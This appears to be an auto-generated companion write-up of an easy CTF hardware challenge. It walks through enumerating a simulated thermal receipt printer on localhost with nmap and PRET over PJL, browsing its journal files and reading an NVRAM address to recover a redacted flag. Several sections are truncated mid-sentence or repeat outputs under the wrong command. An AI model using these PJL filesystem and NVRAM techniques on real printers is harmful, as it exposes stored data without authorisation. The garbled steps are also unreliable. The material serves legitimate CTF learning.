# Synopsis

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-DD440364BCA3840C`
> Repository: hackthebox/cyber-apocalypse-ctf-2026
> Original path: hardware/Thermal Receipt/README.md
> Source: https://github.com/hackthebox/cyber-apocalypse-ctf-2026/blob/9f0a3510866870cff3447ad1a21645c1c911d753/hardware/Thermal%20Receipt/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Cyber Apocalypse CTF 2026
**Difficulty:** 

## Description

Thermal Receipt 11th June 2026 Prepared By: Lean Challenge Author(s): Lean Difficulty: Easy Classification: Official

## Concept

Thermal Receipt 11th June 2026 Prepared By: Lean Challenge Author(s): Lean Difficulty: Easy Classification: Official

## Objective

Reproduce the documented solution for Synopsis and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Basic TCP service enumeration
- Basic familiarity with embedded peripheral interfaces
- Ability to use protocol-specific tooling
- Basic file and output inspection from an interactive tool

## Tools

nmap, python, file

## Phases

### analysis: PJL in the Context of This Challenge

PJL is a printer job language commonly supported by network printers. It can expose device information, environment variables, status, and filesystem operations. In this challenge, the useful PJL command families are: The service also supports the Universal Exit Language prefix and suffix used by printer tooling: That makes it compatible with PRET's PJL backend instead of requiring players to write a custom client. References: https://github.com/RUB-NDS/PRET https://minisoft.com/support/wp-conte

**Expected:** @PJL INFO ID
@PJL INFO CONFIG
@PJL INFO VARIABLES
@PJL INFO FILESYS
@PJL FSDIRLIST NAME="0:/..." ENTRY=1 COUNT=65535
@PJL FSQUERY NAME="0:/..."
@PJL FSUPLOAD NAME="0:/..." OFFSET=0 SIZE=
...
\x1b%-12345X

### analysis: PRET Workflow

PRET provides a UNIX-like shell over printer languages. In PJL mode, commands such as id, info, ls, cd, cat, and get are translated into PJL requests and parsed back into a user-friendly form. The expected connection command is: Once connected, the challenge should feel like browsing a small embedded filesystem rather than attacking a web service.

```bash
python3 pret.py 127.0.0.1:9100 pjl
```

### analysis: Electronic Journal And NVRAM Workflow

Many POS deployments retain an electronic journal so receipts can be audited or reprinted later. This challenge models that behavior with a few closed jobs: The latest closed receipt is receipt_0003.txt. It contains ESC/POS-style formatting bytes mixed with printable receipt text, so PRET's cat command is enough to reveal the recovery pointer. The catch is that the latest receipt contains only an NVRAM pointer: PRET's PJL mode includes nvram read . The simulated printer returns both the numeric

**Expected:** 0:/journal/receipt_0000.txt
0:/journal/receipt_0001.txt
0:/journal/receipt_0002.txt
0:/journal/receipt_0003.txt
0:/journal/last.txt
...
AUTH CODE: STORED IN NVRAM
NVRAM REF: EJ_AUTH_0421 ADDR=53264 LEN=27

### analysis: Step 1 - Connect With PRET In PJL Mode

The target exposes only a raw printer socket. A normal HTTP request or telnet-style interaction does not produce a useful banner. The intended first action is to use PRET in PJL mode and let it initialize the printer session. Manual enumeration before connecting Useful output: This tells us to treat the service as a raw printer endpoint, not as HTTP, SSH, or a custom TCP menu. Shell command Successful connection: This confirms that the printer responds to PJL INFO ID queries and that PRET can pa

```bash
nmap -sT -sV -Pn -p 9100 127.0.0.1
```

**Expected:** PORT     STATE SERVICE    VERSION
9100/tcp open  jetdirect?
...
Connection to 127.0.0.1:9100 established

127.0.0.1:9100:/> id
RiverGate RG-T80II Thermal Receipt Printer

### analysis: Step 1 - Connect With PRET In PJL Mode (command 2)

The target exposes only a raw printer socket. A normal HTTP request or telnet-style interaction does not produce a useful banner. The intended first action is to use PRET in PJL mode and let it initialize the printer session. Manual enumeration before connecting Useful output: This tells us to treat the service as a raw printer endpoint, not as HTTP, SSH, or a custom TCP menu. Shell command Successful connection: This confirms that the printer responds to PJL INFO ID queries and that PRET can pa

```bash
python3 pret.py 127.0.0.1:9100 pjl
```

**Expected:** PORT     STATE SERVICE    VERSION
9100/tcp open  jetdirect?
...
Connection to 127.0.0.1:9100 established

127.0.0.1:9100:/> id
RiverGate RG-T80II Thermal Receipt Printer

### enumeration: Step 2 - Enumerate Device Information

PRET's information commands expose the model, firmware, personality, and environment variables. The variables output reveals the retained-job pointer. Manual enumeration before browsing storage Useful output: The important observation is that the printer keeps its electronic-journal index in NVRAM. The filesystem still has to be browsed, but the final authorization code will not be in the journal file itself.

**Expected:** id
info config
env
info filesys
...
Connection to 127.0.0.1:9100 established

127.0.0.1:9100:/> id
RiverGate RG-T80II Thermal Receipt Printer
127.0.0.1:9100:/> info config
MODEL=RG-T80II
FIRMWARE=3.18
SERIALNUMBER=RGT80-042-9100
PERSONALITY=PJL,PCL,ESC/POS
EJOURNAL=ON
127.0.0.1:9100:/> env
LANG=PJL [2 RANGE]
RET=ON [2 RANGE]
EJOURNAL=ON [2 RANGE]
EJINDEX=NVRAM [READONLY]
127.0.0.1:9100:/> info filesys
VOLUME TYPE TOTAL FREE LOCATION
0: TYPE=DIR TOTAL=65536 FREE=49152 LOCATION=FLASH

### analysis: Step 3 - Browse the PJL Filesystem

The root volume is small. Listing it reveals a configuration directory, a spool directory, a readme, and the journal directory. Manual enumeration before choosing a receipt Expected output: This turns the problem into normal file recovery from the printer's embedded storage. The last.txt journal pointer confirms that receipt_0003.txt is the latest closed receipt instead of relying only on filename ordering.

**Expected:** ls
cat config/device.txt
cd journal
ls
cat last.txt
...
Connection to 127.0.0.1:9100 established

127.0.0.1:9100:/> ls
d        -   config
d        -   journal
-       97   readme.txt
d        -   spool
127.0.0.1:9100:/> cat config/device.txt
MODEL=RG-T80II
FW=3.18
CMDSET=PJL/PCL/ESC-POS
EJOURNAL=ON
LAST_CLOSED_SLOT=NVRAM:EJ_LAST
127.0.0.1:9100:/> cd journal
127.0.0.1:9100:/journal> ls
-       17   last.txt
-      191   receipt_0000.txt
-      192   receipt_0001.txt
-      195   receipt_0002.txt
-      241   receipt_0003.txt
127.0.0.1:9100:/journal> cat last.txt
receipt_0003.txt

### exploitation: Step 4 - Recover the Latest Receipt

The latest closed receipt is receipt_0003.txt. PRET can either print it to the console with cat or save it locally with get. Manual enumeration before reading NVRAM PRET prints ESC/POS control bytes around the receipt body. The printable receipt output is: The receipt confirms that the value we need was mirrored into NVRAM rather than retained in the journal file itself. The fields to carry forward are:

**Expected:** cat receipt_0003.txt
...
127.0.0.1:9100:/journal> env
LANG=PJL [2 RANGE]
RET=ON [2 RANGE]
EJOURNAL=ON [2 RANGE]
EJINDEX=NVRAM [READONLY]
127.0.0.1:9100:/journal> cat receipt_0003.txt
EASTREACH RATION KIOSK
------------------------------
DATE: 2026-06-01 00:17:33
GATE: ASH-03
CARGO: BRINE FILTERS
SEAL FEE: 42.10
AUTH CODE: STORED IN NVRAM
NVRAM REF: EJ_AUTH_0421 ADDR=53264 LEN=27
------------------------------
...
ADDR=53264
LEN=27

### analysis: Step 5 - Read NVRAM With PRET

PRET has a built-in NVRAM helper for PJL-speaking printers. Use the address from the receipt. Manual enumeration before extracting the flag Useful output: The NVRAM index and receipt reference agree, so read the referenced address. PRET command Successful output: This completes the intended path: the receipt gives the address context, and NVRAM contains the actual authorization code.

**Expected:** env
cat receipt_0003.txt
...
127.0.0.1:9100:/journal> cat receipt_0003.txt
EASTREACH RATION KIOSK
------------------------------
DATE: 2026-06-01 00:17:33
GATE: ASH-03
CARGO: BRINE FILTERS
SEAL FEE: 42.10
AUTH CODE: STORED IN NVRAM
NVRAM REF: EJ_AUTH_0421 ADDR=53264 LEN=27
------------------------------
...
nvram read 53264
...
127.0.0.1:9100:/journal> nvram read 53264
ADDRESS=53264 DATA=72
ASCII="<REDACTED_FLAG>"

## Source

- Repository: `hackthebox/cyber-apocalypse-ctf-2026`
- Path: `hardware/Thermal Receipt/README.md`
- Commit: `9f0a3510866870cff3447ad1a21645c1c911d753`
- URL: https://github.com/hackthebox/cyber-apocalypse-ctf-2026/blob/9f0a3510866870cff3447ad1a21645c1c911d753/hardware/Thermal%20Receipt/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
